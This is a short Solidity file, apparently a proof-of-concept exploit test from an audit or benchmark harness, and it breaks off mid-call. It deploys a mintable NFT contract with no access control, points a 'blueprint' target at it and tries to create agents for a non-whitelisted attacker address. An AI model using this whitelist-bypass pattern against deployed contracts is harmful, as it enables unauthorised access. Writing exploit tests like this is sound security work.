// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_201_L00_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_201_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        SimpleNFT_201_L00_r1 nft = new SimpleNFT_201_L00_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker whitelisted");

        _directCreateAgentWithNFT(attacker